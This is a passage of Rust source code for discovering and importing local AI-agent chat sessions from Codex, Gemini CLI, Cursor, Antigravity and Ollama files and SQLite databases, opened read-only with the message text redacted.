                    .map(str::trim)
                    .filter(|s| !s.is_empty() && !is_codex_boilerplate(s))
                else {
                    continue;
                };
                if txt.starts_with(MIRK_CONTEXT_PROMPT_MARKER) {
                    continue;
                }
                let ts = v
                    .get("ts")
                    .or_else(|| v.get("timestamp"))
                    .and_then(epoch_to_rfc3339);
                let i = *idx_map.entry(sid.to_string()).or_insert_with(|| {
                    let pos = grouped.len();
                    grouped.push((sid.to_string(), Vec::new()));
                    pos
                });
                grouped[i].1.push(ImportedTurn {
                    role: "user".to_string(),
                    content: redact_sensitive_text(txt),
                    model_hint: None,
                    tool_actions: Vec::new(),
                    timestamp: ts,
                    key: None,
                });
            }
            for (sid, turns) in grouped {
                if turns.is_empty() {
                    continue;
                }
                let title = title_from_text(&turns[0].content);
                existing_ids.insert(sid.clone());
                let sess = ImportedAgentSession {
                    source: ExternalAgentSource::CodexCli,
                    resume_cmd: is_safe_resume_id(&sid).then(|| format!("codex resume {sid}")),
                    external_session_id: sid,
                    folder: "codex-history".to_string(),
                    working_dir: None,
                    title: if title.is_empty() {
                        "Codex CLI session".to_string()
                    } else {
                        title
                    },
                    subagent_count: 0,
                    touched_files: Vec::new(),
                    turns,
                    transcript_path: hist.to_string_lossy().to_string(),
                    bad_lines: 0,
                };
                discovered.push(sess.into());
                report.note_source(ExternalAgentSource::CodexCli, &hist, true, 1);
            }
        }
    }
}

/// Recovers any Gemini CLI sessions recorded in `<gemini_tmp>/<slug>/logs.json` that do not have a
/// corresponding `chats/session-*.{jsonl,json}` file.
fn parse_gemini_logs_json_fallback(
    gemini_tmp: &Path,
    projects_map: &HashMap<String, String>,
    existing_ids: &HashSet<String>,
) -> Vec<ImportedAgentSession> {
    let Ok(entries) = std::fs::read_dir(gemini_tmp) else {
        return Vec::new();
    };
    let mut recovered = Vec::new();
    for e in entries.filter_map(|e| e.ok()) {
        let slug_dir = e.path();
        if !slug_dir.is_dir() {
            continue;
        }
        let logs_file = slug_dir.join("logs.json");
        if !logs_file.is_file() {
            continue;
        }
        let Ok(raw) = read_transcript_lossy(&logs_file) else {
            continue;
        };
        let Ok(Value::Array(items)) = serde_json::from_str::<Value>(&raw) else {
            continue;
        };
        let (folder, working_dir) = resolve_gemini_project_context(&logs_file, Some(projects_map));
        let mut grouped: Vec<(String, Vec<ImportedTurn>)> = Vec::new();
        let mut idx_map: HashMap<String, usize> = HashMap::new();
        for item in items {
            let Some(sid) = item
                .get("sessionId")
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
            else {
                continue;
            };
            if existing_ids.contains(sid) {
                continue;
            }
            let role = match item.get("type").and_then(Value::as_str).unwrap_or("user") {
                "user" | "human" => "user",
                "gemini" | "assistant" | "model" => "assistant",
                _ => continue,
            };
            let Some(msg) = item
                .get("message")
                .or_else(|| item.get("content"))
                .and_then(Value::as_str)
                .map(str::trim)
                .filter(|s| !s.is_empty() && !s.starts_with(MIRK_CONTEXT_PROMPT_MARKER))
            else {
                continue;
            };
            let i = *idx_map.entry(sid.to_string()).or_insert_with(|| {
                let pos = grouped.len();
                grouped.push((sid.to_string(), Vec::new()));
                pos
            });
            grouped[i].1.push(ImportedTurn {
                role: role.to_string(),
                content: redact_sensitive_text(msg),
                model_hint: None,
                tool_actions: Vec::new(),
                timestamp: item.get("timestamp").and_then(epoch_to_rfc3339),
                key: item
                    .get("messageId")
                    .and_then(|m| {
                        m.as_i64()
                            .map(|n| n.to_string())
                            .or_else(|| m.as_str().map(ToString::to_string))
                    })
                    .map(|id| format!("gmlog:{id}")),
            });
        }
        for (sid, turns) in grouped {
            if turns.is_empty() {
                continue;
            }
            let title = title_from_text(&turns[0].content);
            recovered.push(ImportedAgentSession {
                source: ExternalAgentSource::GeminiCli,
                resume_cmd: is_safe_resume_id(&sid).then(|| format!("gemini --resume {sid}")),
                external_session_id: sid,
                folder: folder.clone(),
                working_dir: working_dir.clone(),
                title: if title.is_empty() {
                    "Gemini CLI session".to_string()
                } else {
                    title
                },
                subagent_count: 0,
                touched_files: Vec::new(),
                turns,
                transcript_path: logs_file.to_string_lossy().to_string(),
                bad_lines: 0,
            });
        }
    }
    recovered
}

fn extract_lexical_richtext(node: &Value, out: &mut String) {
    match node {
        Value::Object(map) => {
            if let Some(t) = map.get("text").and_then(Value::as_str) {
                out.push_str(t);
            }
            if map.get("type").and_then(Value::as_str) == Some("linebreak") {
                out.push('\n');
            }
            if let Some(children) = map.get("children").and_then(Value::as_array) {
                for (idx, child) in children.iter().enumerate() {
                    extract_lexical_richtext(child, out);
                    let child_type = child.get("type").and_then(Value::as_str).unwrap_or("");
                    if matches!(child_type, "paragraph" | "code" | "listitem" | "quote")
                        && idx + 1 < children.len()
                    {
                        out.push('\n');
                    }
                }
            }
            if let Some(root) = map.get("root") {
                extract_lexical_richtext(root, out);
            }
        }
        Value::String(s) => {
            let t = s.trim();
            if t.starts_with('{') {
                if let Ok(parsed) = serde_json::from_str::<Value>(t) {
                    extract_lexical_richtext(&parsed, out);
                    return;
                }
            }
            out.push_str(s);
        }
        _ => {}
    }
}

fn sql_value_to_json(raw: rusqlite::types::Value) -> Option<Value> {
    use rusqlite::types::Value as SqlValue;
    let text = match raw {
        SqlValue::Text(t) => t,
        SqlValue::Blob(b) => String::from_utf8_lossy(&b).into_owned(),
        _ => return None,
    };
    let trimmed = text.trim_matches(|c: char| c.is_whitespace() || c == '\0');
    if trimmed.is_empty() {
        return None;
    }
    serde_json::from_str(trimmed).ok()
}

struct ParsedCursorBubble {
    role: String,
    text: String,
    tools: Vec<String>,
    model_hint: Option<String>,
    timestamp: Option<String>,
    key: Option<String>,
}

fn parse_cursor_bubble_value(
    b: &Value,
    header_type: Option<i64>,
    source: ExternalAgentSource,
    touched_files: &mut BTreeSet<String>,
) -> Option<ParsedCursorBubble> {
    let type_num = b.get("type").and_then(Value::as_i64).or(header_type);
    let role = if let Some(n) = type_num {
        match n {
            1 => "user",
            2 => "assistant",
            _ => return None,
        }
    } else {
        match b
            .get("type")
            .or_else(|| b.get("role"))
            .and_then(Value::as_str)
        {
            Some("user" | "human") => "user",
            Some("ai" | "assistant" | "bot" | "model") => "assistant",
            _ => return None,
        }
    };

    let mut text = b
        .get("text")
        .or_else(|| b.get("rawText"))
        .or_else(|| b.get("markdown"))
        .and_then(Value::as_str)
        .unwrap_or("")
        .trim()
        .to_string();
    if text.is_empty() {
        if let Some(rt) = b.get("richText") {
            let mut buf = String::new();
            extract_lexical_richtext(rt, &mut buf);
            text = buf.trim().to_string();
        }
    }

    let mut tools = Vec::new();
    if let Some(tfd) = b.get("toolFormerData") {
        if let Some(tname) = tfd
            .get("name")
            .or_else(|| tfd.get("toolName"))
            .and_then(Value::as_str)
            .filter(|s| !s.is_empty())
        {
            tools.push(tname.to_string());
        }
        for arg_key in ["params", "rawArgs", "args", "input"] {
            if let Some(a) = tfd.get(arg_key) {
                extract_tool_paths_from_json(a, touched_files);
            }
        }
    }
    if let Some(ctx_files) = b
        .get("context")
        .and_then(|c| c.get("fileSelections"))
        .and_then(Value::as_array)
    {
        for f in ctx_files {
            if let Some(uri) = f
                .get("uri")
                .and_then(|u| u.get("fsPath").or_else(|| u.get("path")).or(Some(u)))
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
            {
                touched_files.insert(file_uri_to_path(uri));
            }
        }
    }

    let model_hint = b
        .get("modelInfo")
        .and_then(|m| m.get("modelName"))
        .or_else(|| b.get("model"))
        .and_then(Value::as_str)
        .filter(|s| !s.is_empty())
        .map(ToString::to_string)
        .or_else(|| Some(source.display_name().to_string()));
    let timestamp = b
        .get("createdAt")
        .or_else(|| b.get("timestamp"))
        .or_else(|| b.get("timingInfo").and_then(|ti| ti.get("clientStartTime")))
        .and_then(epoch_to_rfc3339);
    let key = b
        .get("bubbleId")
        .or_else(|| b.get("id"))
        .and_then(Value::as_str)
        .filter(|s| !s.is_empty())
        .map(|id| format!("cdk:{id}"));

    Some(ParsedCursorBubble {
        role: role.to_string(),
        text,
        tools,
        model_hint,
        timestamp,
        key,
    })
}

/// Reads modern Cursor IDE & Antigravity Desktop conversations from `User/globalStorage/state.vscdb`
/// table `cursorDiskKV` in strict `SQLITE_OPEN_READ_ONLY` mode using **only** indexed B-tree primary
/// key range (`composerData:`) and point (`bubbleId:<cid>:<bid>`) queries — never full-table scanning.
pub fn parse_ide_global_cursor_disk_kv(
    global_vscdb_path: &Path,
    source: ExternalAgentSource,
    max_sessions: usize,
) -> Vec<ImportedAgentSession> {
    let Ok(conn) = rusqlite::Connection::open_with_flags(
        global_vscdb_path,
        rusqlite::OpenFlags::SQLITE_OPEN_READ_ONLY | rusqlite::OpenFlags::SQLITE_OPEN_NO_MUTEX,
    ) else {
        return Vec::new();
    };
    if !sqlite_has_table(&conn, "cursorDiskKV") {
        return Vec::new();
    }

    // Indexed primary-key range scan: ASCII ':' is 0x3A, ';' is 0x3B, so this touches ONLY `composerData:*`.
    let Ok(mut comp_stmt) = conn.prepare(
        "SELECT key, value FROM cursorDiskKV WHERE key >= 'composerData:' AND key < 'composerData;'",
    ) else {
        return Vec::new();
    };
    let Ok(rows) = comp_stmt.query_map([], |r| {
        Ok((
            r.get::<_, String>(0)?,
            r.get::<_, rusqlite::types::Value>(1)?,
        ))
    }) else {
        return Vec::new();
    };

    let mut composers: Vec<(String, i64, Value)> = Vec::new();
    for (key, raw_val) in rows.filter_map(|r| r.ok()) {
        let Some(cid) = key.strip_prefix("composerData:").filter(|s| !s.is_empty()) else {
            continue;
        };
        let Some(val) = sql_value_to_json(raw_val) else {
            continue;
        };
        let sort_ts = val
            .get("lastUpdatedAt")
            .or_else(|| val.get("createdAt"))
            .and_then(|v| {
                v.as_i64().or_else(|| {
                    v.as_str()
                        .and_then(|s| chrono::DateTime::parse_from_rfc3339(s).ok())
                        .map(|d| d.timestamp_millis())
                })
            })
            .unwrap_or(0);
        composers.push((cid.to_string(), sort_ts, val));
    }

    composers.sort_by(|a, b| b.1.cmp(&a.1).then_with(|| a.0.cmp(&b.0)));
    composers.truncate(max_sessions.max(1));

    let Ok(mut bubble_stmt) = conn.prepare("SELECT value FROM cursorDiskKV WHERE key = ?1") else {
        return Vec::new();
    };

    let prefix = if source == ExternalAgentSource::Antigravity {
        "ag-composer"
    } else {
        "cur-composer"
    };
    let default_folder = format!("{}-workspace", source.as_str().trim_end_matches("_ide"));
    let mut out = Vec::new();

    for (cid, _, comp) in composers {
        let comp_ts = comp
            .get("lastUpdatedAt")
            .or_else(|| comp.get("createdAt"))
            .and_then(epoch_to_rfc3339);
        let mut touched_files = BTreeSet::new();
        let mut raw_bubbles: Vec<(Value, Option<i64>)> = Vec::new();

        if let Some(headers) = comp
            .get("fullConversationHeadersOnly")
            .and_then(Value::as_array)
            .filter(|h| !h.is_empty())
        {
            for h in headers {
                let Some(bid) = h
                    .get("bubbleId")
                    .and_then(Value::as_str)
                    .filter(|s| !s.is_empty())
                else {
                    continue;
                };
                let h_type = h.get("type").and_then(Value::as_i64);
                let k1 = format!("bubbleId:{cid}:{bid}");
                let fetched = bubble_stmt
                    .query_row([&k1], |r| r.get::<_, rusqlite::types::Value>(0))
                    .ok()
                    .and_then(sql_value_to_json)
                    .or_else(|| {
                        let k2 = format!("bubbleId:{bid}");
                        bubble_stmt
                            .query_row([&k2], |r| r.get::<_, rusqlite::types::Value>(0))
                            .ok()
                            .and_then(sql_value_to_json)
                    });
                if let Some(bval) = fetched {
                    raw_bubbles.push((bval, h_type));
                }
            }
        }
        if raw_bubbles.is_empty() {
            if let Some(inline) = comp.get("conversation").and_then(Value::as_array) {
                for b in inline {
                    raw_bubbles.push((b.clone(), None));
                }
            }
        }

        let mut turns: Vec<ImportedTurn> = Vec::new();
        let mut pending_tools: Vec<String> = Vec::new();

        for (bval, h_type) in &raw_bubbles {
            let Some(ParsedCursorBubble {
                role,
                text,
                mut tools,
                model_hint,
                timestamp: ts,
                key,
            }) = parse_cursor_bubble_value(bval, *h_type, source, &mut touched_files)
            else {
                continue;
            };
            if text.is_empty() {
                if role == "assistant" {
                    pending_tools.append(&mut tools);
                }
                continue;
            }
            if role == "assistant" {
                let mut merged = std::mem::take(&mut pending_tools);
                merged.append(&mut tools);
                tools = dedup_keep_order(merged);
            } else {
                pending_tools.clear();
            }
            turns.push(ImportedTurn {
                role,
                content: redact_sensitive_text(&text),
                model_hint,
                tool_actions: tools,
                timestamp: ts.or_else(|| comp_ts.clone()),
                key,
            });
        }
        if !pending_tools.is_empty() && !turns.is_empty() {
            let tools = dedup_keep_order(pending_tools);
            if let Some(last_asst) = turns.iter_mut().rev().find(|t| t.role == "assistant") {
                let mut merged = std::mem::take(&mut last_asst.tool_actions);
                merged.extend(tools);
                last_asst.tool_actions = dedup_keep_order(merged);
            } else {
                turns.push(ImportedTurn {
                    role: "assistant".to_string(),
                    content: format!("Tools run: {}", tools.join(", ")),
                    model_hint: Some(source.display_name().to_string()),
                    tool_actions: tools,
                    timestamp: comp_ts.clone(),
                    key: None,
                });
            }
        }
        if turns.is_empty() {
            continue;
        }

        let working_dir = ["workspaceUri", "workspacePath", "cwd", "rootPath"]
            .iter()
            .find_map(|k| comp.get(*k).and_then(Value::as_str))
            .filter(|s| !s.is_empty())
            .map(file_uri_to_path);
        let folder = working_dir
            .as_deref()
            .and_then(last_path_segment)
            .or_else(|| {
                touched_files
                    .iter()
                    .next()
                    .and_then(|p| Path::new(p).parent())
                    .and_then(|p| p.to_str())
                    .and_then(last_path_segment)
            })
            .unwrap_or_else(|| default_folder.clone());
        let title = ["name", "title", "subtitle"]
            .iter()
            .find_map(|k| comp.get(*k).and_then(Value::as_str))
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(|s| s.chars().take(72).collect::<String>())
            .or_else(|| {
                turns
                    .iter()
                    .find(|t| t.role == "user")
                    .map(|t| title_from_text(&t.content))
                    .filter(|s| !s.is_empty())
            })
            .unwrap_or_else(|| format!("{} Composer", source.display_name()));

        out.push(ImportedAgentSession {
            source,
            external_session_id: format!("{prefix}-{cid}"),
            folder,
            working_dir,
            title,
            resume_cmd: None,
            subagent_count: 0,
            touched_files: touched_files.into_iter().collect(),
            turns,
            transcript_path: global_vscdb_path.to_string_lossy().to_string(),
            bad_lines: 0,
        });
    }

    out
}

/// Reads Ollama Desktop App (`Ollama/db.sqlite`) chat histories in strict `SQLITE_OPEN_READ_ONLY`
/// mode (`chats`, `messages`, `tool_calls`), skipping `users`, `settings`, and binary blobs.
pub fn parse_ollama_desktop_sqlite(db_path: &Path, max_chats: usize) -> Vec<ImportedAgentSession> {
    let Ok(conn) = rusqlite::Connection::open_with_flags(
        db_path,
        rusqlite::OpenFlags::SQLITE_OPEN_READ_ONLY | rusqlite::OpenFlags::SQLITE_OPEN_NO_MUTEX,
    ) else {
        return Vec::new();
    };
    if !sqlite_has_table(&conn, "chats") || !sqlite_has_table(&conn, "messages") {
        return Vec::new();
    }

    let chat_cols = sqlite_table_columns(&conn, "chats");
    let msg_cols = sqlite_table_columns(&conn, "messages");
    if !chat_cols.contains("id") || !msg_cols.contains("chat_id") || !msg_cols.contains("role") {
        return Vec::new();
    }
    let has_tool_calls = sqlite_has_table(&conn, "tool_calls")
        && sqlite_table_columns(&conn, "tool_calls").contains("message_id");

    let chat_title_col = if chat_cols.contains("title") {
        "title"
    } else {
        "NULL"
    };
    let chat_ts_col = if chat_cols.contains("updated_at") {
        "updated_at"
    } else if chat_cols.contains("created_at") {
        "created_at"
    } else {
        "NULL"
    };
    let chat_sql = format!(
        "SELECT CAST(id AS TEXT), {chat_title_col}, CAST({chat_ts_col} AS TEXT) FROM chats ORDER BY {chat_ts_col} DESC LIMIT ?1"
    );
    let Ok(mut chat_stmt) = conn.prepare(&chat_sql) else {
        return Vec::new();
    };
    let Ok(chat_rows) = chat_stmt.query_map([max_chats.max(1) as i64], |r| {
        Ok((
            r.get::<_, String>(0)?,
            r.get::<_, Option<String>>(1).ok().flatten(),
            r.get::<_, Option<String>>(2).ok().flatten(),
        ))
    }) else {
        return Vec::new();
    };

    let msg_id_col = if msg_cols.contains("id") {
        "CAST(id AS TEXT)"
    } else {
        "CAST(rowid AS TEXT)"
    };
    let msg_content_col = if msg_cols.contains("content") {
        "content"
    } else {
        "''"
    };
    let msg_model_col = if msg_cols.contains("model") {
        "model"
    } else {
        "NULL"
    };
    let msg_ts_col = if msg_cols.contains("created_at") {
        "CAST(created_at AS TEXT)"
    } else {
        "NULL"
    };
    let msg_order = if msg_cols.contains("created_at") {
        "created_at ASC, rowid ASC"
    } else {
        "rowid ASC"
    };
    let msg_sql = format!(
        "SELECT {msg_id_col}, role, {msg_content_col}, {msg_model_col}, {msg_ts_col} FROM messages WHERE CAST(chat_id AS TEXT) = ?1 ORDER BY {msg_order}"
    );
    let Ok(mut msg_stmt) = conn.prepare(&msg_sql) else {
        return Vec::new();
    };

    let mut out = Vec::new();
    for (chat_id, chat_title, chat_ts) in chat_rows.filter_map(|r| r.ok()) {
        let fallback_ts = chat_ts
            .as_deref()
            .and_then(|s| epoch_to_rfc3339(&Value::String(s.to_string())));
        let Ok(mrows) = msg_stmt.query_map([&chat_id], |r| {
            Ok((
                r.get::<_, String>(0)?,
                r.get::<_, String>(1)?,
                r.get::<_, Option<String>>(2)
                    .ok()
                    .flatten()
                    .unwrap_or_default(),
                r.get::<_, Option<String>>(3).ok().flatten(),
                r.get::<_, Option<String>>(4).ok().flatten(),
            ))
        }) else {
            continue;
        };

        let mut turns = Vec::new();
        for (mid, role_raw, content, model, mts) in mrows.filter_map(|r| r.ok()) {
            let role = match role_raw.trim().to_ascii_lowercase().as_str() {
                "user" | "human" => "user",
                "assistant" | "model" | "ai" => "assistant",
                _ => continue,
            };
            let mut tools = Vec::new();
            if has_tool_calls && role == "assistant" {
                if let Ok(mut tstmt) = conn.prepare(
                    "SELECT function_name FROM tool_calls WHERE CAST(message_id AS TEXT) = ?1",
                ) {
                    if let Ok(trows) = tstmt.query_map([&mid], |r| r.get::<_, String>(0)) {
                        tools.extend(trows.filter_map(|r| r.ok()).filter(|s| !s.is_empty()));
                    }
                }
            }
            let cleaned = content.trim();
            if cleaned.is_empty() && tools.is_empty() {
                continue;
            }
            let text = if cleaned.is_empty() {
                format!("Tools run: {}", tools.join(", "))
            } else {
                redact_sensitive_text(cleaned)
            };
            let ts = mts
                .as_deref()
                .and_then(|s| epoch_to_rfc3339(&Value::String(s.to_string())))
                .or_else(|| fallback_ts.clone());
            turns.push(ImportedTurn {
                role: role.to_string(),
                content: text,
                model_hint: model.filter(|m| !m.trim().is_empty()),
                tool_actions: dedup_keep_order(tools),
                timestamp: ts,
                key: Some(format!("ol:{mid}")),
            });
        }

        if turns.is_empty() {
            continue;
        }
        let title = chat_title
            .as_deref()
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(|s| s.chars().take(72).collect::<String>())
            .or_else(|| {
                turns
                    .iter()
                    .find(|t| t.role == "user")
                    .map(|t| title_from_text(&t.content))
                    .filter(|s| !s.is_empty())
            })
            .unwrap_or_else(|| "Ollama chat".to_string());
        out.push(ImportedAgentSession {
            source: ExternalAgentSource::OllamaApp,
            external_session_id: format!("ollama-{chat_id}"),
            folder: "Ollama".to_string(),
            working_dir: None,
            title,
            resume_cmd: None,
            subagent_count: 0,
            touched_files: Vec::new(),
            turns,
            transcript_path: db_path.to_string_lossy().to_string(),
            bad_lines: 0,
        });
    }

    out
}

/// Automatically discovers local coding & desktop agent chat histories on the developer's machine
/// (Windows Win32 & MSIX, macOS, Linux, and WSL) across Claude Code, Claude Desktop (Code & Cowork),
/// OpenAI Codex CLI & ChatGPT Desktop, Google Gemini CLI, Antigravity, Cursor IDE, and Ollama Desktop.
pub fn discover_default_local_agent_sessions() -> Vec<ImportedAgentSession> {
    discover_default_local_agent_sessions_with_report().0
}

/// Like [`discover_default_local_agent_sessions`], also returning the scan report.
pub fn discover_default_local_agent_sessions_with_report() -> (Vec<ImportedAgentSession>, ScanReport)
{
    let (found, report) = discover_local_sessions(false);
    (found.into_iter().map(|f| f.session).collect(), report)
}

/// The same sessions and report for scans that repeat: JSONL transcripts that did not change since
/// this process last read them are listed without being opened (see [`FoundSession::is_unread`]).
pub fn discover_local_sessions_incrementally() -> (Vec<FoundSession>, ScanReport) {
    discover_local_sessions(true)
}

fn discover_local_sessions(incremental: bool) -> (Vec<FoundSession>, ScanReport) {
    let mut discovered: Vec<FoundSession> = Vec::new();
    let mut report = ScanReport::default();
    let max_files = max_files_per_root();
    let home = std::env::var_os("USERPROFILE")
        .or_else(|| std::env::var_os("HOME"))
        .map(PathBuf::from);

    let Some(home_dir) = home else {
        return (discovered, report);
    };
    let homes = candidate_user_homes(&home_dir);
    let roaming_appdatas = candidate_roaming_appdatas(&homes);
    let local_appdatas = candidate_local_appdatas(&homes);
    let in_cloud_sandbox = Path::new("/opt/antigravity/tokens").exists();

    fn scan_into(
        dir: &Path,
        src: ExternalAgentSource,
        max_files: usize,
        incremental: bool,
        discovered: &mut Vec<FoundSession>,
        report: &mut ScanReport,
    ) {
        let (sessions, rep) = scan_transcript_directory(dir, src, max_files, incremental);
        report.merge(&rep);
        report.note_source(src, dir, true, sessions.len());
        discovered.extend(sessions);
    }

    // 1. Claude Code CLI (`$CLAUDE_CONFIG_DIR/projects` + `~/.claude/projects` + `history.jsonl` fallback)
    let mut claude_bases: Vec<PathBuf> = Vec::new();
    if let Some(cfg) = std::env::var_os("CLAUDE_CONFIG_DIR").map(PathBuf::from) {
        push_unique_dir(&mut claude_bases, cfg);
    }
    for h in &homes {
        push_unique_dir(&mut claude_bases, h.join(".claude"));
    }
    let mut claude_cli_seen = false;
    for base in &claude_bases {
        let projects = base.join("projects");
        if projects.is_dir() {
            claude_cli_seen = true;
            scan_into(
                &projects,
                ExternalAgentSource::ClaudeCode,
                max_files,
                incremental,
                &mut discovered,
                &mut report,
            );
        }
        let hist = base.join("history.jsonl");
        if hist.is_file() {
            let existing: HashSet<String> = discovered
                .iter()
                .filter(|s| s.source == ExternalAgentSource::ClaudeCode)
                .map(|s| s.external_session_id.clone())
                .collect();
            let recovered = parse_claude_history_jsonl_fallback(&hist, &existing);
            if !recovered.is_empty() {
                claude_cli_seen = true;
                report.note_source(
                    ExternalAgentSource::ClaudeCode,
                    &hist,
                    true,
                    recovered.len(),
                );
                discovered.extend(recovered.into_iter().map(FoundSession::from));
            }
        }
    }
    if !claude_cli_seen {
        report.note_source(
            ExternalAgentSource::ClaudeCode,
            &home_dir.join(".claude/projects"),
            false,
            0,
        );
    }

    // 1b. Claude Desktop App (`claude-code-sessions` & `local-agent-mode-sessions` across Win32, MSIX, macOS, Linux)
    let mut claude_desktop_roots: Vec<PathBuf> = Vec::new();
    for r in &roaming_appdatas {
        push_unique_dir(&mut claude_desktop_roots, r.join("Claude"));
    }
    for msix_root in expand_msix_roaming_roots(&local_appdatas, "Claude_", "Claude") {
        push_unique_dir(&mut claude_desktop_roots, msix_root);
    }
    let claude_cli_ids: HashSet<String> = discovered
        .iter()
        .filter(|s| s.source == ExternalAgentSource::ClaudeCode)
        .map(|s| s.external_session_id.clone())
        .collect();
    for app_root in claude_desktop_roots {
        if app_root.is_dir() {
            let (desk_sessions, desk_rep) = scan_claude_desktop(&app_root, max_files, incremental);
            report.merge(&desk_rep);
            for s in desk_sessions {
                if !claude_cli_ids.contains(&s.external_session_id) {
                    discovered.push(s);
                }
            }
        }
    }

    // 2. OpenAI Codex CLI & ChatGPT Desktop (`$CODEX_HOME`, `~/.codex`, MSIX `OpenAI.Codex_*`, SQLite & history.jsonl)
    let mut codex_bases: Vec<PathBuf> = Vec::new();
    if let Some(ch) = std::env::var_os("CODEX_HOME").map(PathBuf::from) {
        push_unique_dir(&mut codex_bases, ch);
    }
    for h in &homes {
        push_unique_dir(&mut codex_bases, h.join(".codex"));
    }
    for msix_codex in expand_msix_roaming_roots(&local_appdatas, "OpenAI.Codex_", ".codex") {
        push_unique_dir(&mut codex_bases, msix_codex);
    }
    let mut codex_seen = false;
    for codex_base in &codex_bases {
        for sub in ["sessions", "archived_sessions"] {
            let dir = codex_base.join(sub);
            if dir.is_dir() {
                codex_seen = true;
                scan_into(
                    &dir,
                    ExternalAgentSource::CodexCli,
                    max_files,
                    incremental,
                    &mut discovered,
                    &mut report,
                );
            }
        }
        if codex_base.is_dir() {
            discover_codex_sqlite_and_history_fallback(
                codex_base,
                &mut discovered,
                &mut report,
                incremental,
            );
        }
    }
    if !codex_seen
        && !discovered
            .iter()
            .any(|s| s.source == ExternalAgentSource::CodexCli)
    {
        report.note_source(
            ExternalAgentSource::CodexCli,
            &home_dir.join(".codex/sessions"),
            false,
            0,
        );
    }

    // 3. Google Gemini CLI (v0.45+ JSONL + legacy JSON + `.project_root` / `projects.json` + `logs.json`) & Local Antigravity
    if !in_cloud_sandbox {
        let mut gemini_roots: Vec<(PathBuf, PathBuf)> = Vec::new();
        if let Some(gh) = std::env::var_os("GEMINI_CLI_HOME").map(PathBuf::from) {
            let gdir = if gh.ends_with(".gemini") {
                gh
            } else {
                gh.join(".gemini")
            };
            gemini_roots.push((gdir.join("tmp"), gdir));
        }
        if let Some(gd) = std::env::var_os("GEMINI_DATA_DIR").map(PathBuf::from) {
            gemini_roots.push((gd.clone(), gd));
        }
        for h in &homes {
            let ghome = h.join(".gemini");
            gemini_roots.push((ghome.join("tmp"), ghome.clone()));
            gemini_roots.push((h.join(".cache/.gemini/tmp"), ghome.clone()));
            gemini_roots.push((h.join(".config/gemini-cli/sessions"), ghome));
        }
        for r in &roaming_appdatas {
            gemini_roots.push((r.join("gemini-cli/sessions"), home_dir.join(".gemini")));
        }

        let mut visited_g_roots: HashSet<PathBuf> = HashSet::new();
        let mut gemini_seen = false;
        for (g_root, g_home) in gemini_roots {
            if !visited_g_roots.insert(g_root.clone()) || !g_root.is_dir() {
                continue;
            }
            gemini_seen = true;
            let proj_map = load_gemini_projects_map(&g_home);
            scan_into(
                &g_root,
                ExternalAgentSource::GeminiCli,
                max_files,
                incremental,
                &mut discovered,
                &mut report,
            );

            let mut json_chats = Vec::new();
            collect_json_chat_files(&g_root, 0, 4, &mut json_chats);
            let mut gemini_json: Vec<(PathBuf, std::time::SystemTime)> = json_chats
                .into_iter()
                .map(|p| {
                    let m = file_mtime(&p);
                    (p, m)
                })
                .collect();
            sort_newest_first(&mut gemini_json);
            if gemini_json.len() > max_files {
                report.truncated_by_limit += gemini_json.len() - max_files;
                gemini_json.truncate(max_files);
            }
            let existing_gm: HashSet<String> = discovered
                .iter()
                .filter(|s| s.source == ExternalAgentSource::GeminiCli)
                .map(|s| s.external_session_id.clone())
                .collect();
            for (jf, mtime) in gemini_json {
                report.scanned_files += 1;
                match parse_gemini_cli_json_file_with_map(&jf, Some(&proj_map)) {
                    Some(mut sess) => {
                        if !existing_gm.contains(&sess.external_session_id) {
                            sess.fill_missing_timestamps(mtime_rfc3339(mtime).as_deref());
                            discovered.push(sess.into());
                            report.note_source(ExternalAgentSource::GeminiCli, &g_root, true, 1);
                        }
                    }
                    None => report.unreadable_or_empty_files += 1,
                }
            }

            let existing_after: HashSet<String> = discovered
                .iter()
                .filter(|s| s.source == ExternalAgentSource::GeminiCli)
                .map(|s| s.external_session_id.clone())
                .collect();
            let logs_recovered =
                parse_gemini_logs_json_fallback(&g_root, &proj_map, &existing_after);
            if !logs_recovered.is_empty() {
                report.note_source(
                    ExternalAgentSource::GeminiCli,
                    &g_root,
                    true,
                    logs_recovered.len(),
                );
                discovered.extend(logs_recovered.into_iter().map(FoundSession::from));
            }
        }
        if !gemini_seen {
            report.note_source(
                ExternalAgentSource::GeminiCli,
                &home_dir.join(".gemini/tmp"),
                false,
                0,
            );
        }

        for h in &homes {
            for ag_dir in [
                h.join(".gemini/antigravity/brain"),
                h.join(".gemini/antigravity-cli"),
                h.join(".gemini/jetski/brain"),
            ] {
                if ag_dir.is_dir() {
                    scan_into(
                        &ag_dir,
                        ExternalAgentSource::Antigravity,
                        max_files,
                        incremental,
                        &mut discovered,
                        &mut report,
                    );
                }
            }
        }
    }

    // 4. Antigravity Desktop & Cursor IDE read-only SQLite (`globalStorage/state.vscdb` cursorDiskKV + `workspaceStorage/*/state.vscdb`)
    let mut ide_seen: Vec<ExternalAgentSource> = Vec::new();
    for r in &roaming_appdatas {
        for (app_folder, src) in [
            ("Antigravity", ExternalAgentSource::Antigravity),
            ("Cursor", ExternalAgentSource::CursorIde),
        ] {
            let global_db = r.join(app_folder).join("User/globalStorage/state.vscdb");
            if global_db.is_file() {
                ide_seen.push(src);
                report.scanned_files += 1;
                let mtime = file_mtime(&global_db);
                let found = parse_ide_global_cursor_disk_kv(&global_db, src, 250);
                report.note_source(src, &global_db, true, found.len());
                for mut sess in found {
                    sess.fill_missing_timestamps(mtime_rfc3339(mtime).as_deref());
                    discovered.push(sess.into());
                }
            }

            let ws_root = r.join(app_folder).join("User/workspaceStorage");
            if !ws_root.is_dir() {
                continue;
            }
            ide_seen.push(src);
            let Ok(entries) = std::fs::read_dir(&ws_root) else {
                continue;
            };
            let mut dbs: Vec<(PathBuf, std::time::SystemTime)> = entries
                .filter_map(|e| e.ok())
                .map(|e| e.path().join("state.vscdb"))
                .filter(|p| p.is_file())
                .map(|p| {
                    let m = file_mtime(&p);
                    (p, m)
                })
                .collect();
            sort_newest_first(&mut dbs);
            if dbs.len() > max_files {
                report.truncated_by_limit += dbs.len() - max_files;
                dbs.truncate(max_files);
            }
            for (vscdb, mtime) in dbs {
                report.scanned_files += 1;
                let found = parse_ide_vscdb_sessions(&vscdb, src);
                if found.is_empty() {
                    report.unreadable_or_empty_files += 1;
                }
                report.note_source(src, &ws_root, true, found.len());
                for mut sess in found {
                    sess.fill_missing_timestamps(mtime_rfc3339(mtime).as_deref());
